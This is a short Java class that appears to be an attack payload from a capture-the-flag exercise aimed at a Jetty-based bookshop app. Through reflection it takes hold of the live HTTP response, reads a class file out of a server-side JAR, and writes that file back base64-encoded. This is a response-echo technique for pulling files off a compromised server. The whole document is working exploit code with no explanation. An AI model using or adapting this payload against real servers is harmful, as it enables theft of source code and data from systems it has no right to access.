import java.util.zip.*;
import java.nio.file.*;
import java.util.Base64;

public class ZRRun {
  static final String JAR = "/opt/bookshop/reflect.jar";
  static final String ENTRY = "ctf/blueshark/book/ModuleGate$Servlet.class";
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    try (ZipFile z = new ZipFile(JAR)) {
      ZipEntry e = z.getEntry(ENTRY);
      echo(Base64.getEncoder().encodeToString(z.getInputStream(e).readAllBytes()));
    }
  }
}
